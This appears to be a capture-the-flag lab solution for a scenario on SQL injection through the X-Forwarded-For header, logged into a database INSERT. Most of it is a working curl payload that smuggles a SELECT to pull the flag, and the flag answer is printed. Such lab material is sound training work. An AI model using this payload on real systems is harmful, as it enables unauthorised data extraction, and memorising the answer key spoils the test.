# Scenario 008 — SQL injection via X-Forwarded-For header logged to DB

**Port:** 8008 · **Difficulty:** hard · **Mode:** black-box · **Vuln:** SQLI-HEADER

XFF concatenated into INSERT. Smuggle a SELECT via stacked statement:
```
curl -H "X-Forwarded-For: 1.1.1.1'),(SELECT value FROM flag)-- -" \
     http://localhost:8008/
curl http://localhost:8008/admin/audit
```
Recent audit row will contain the flag.

## Flag
`FLAG{1f807998450d4d5714a4f43195f72665}`
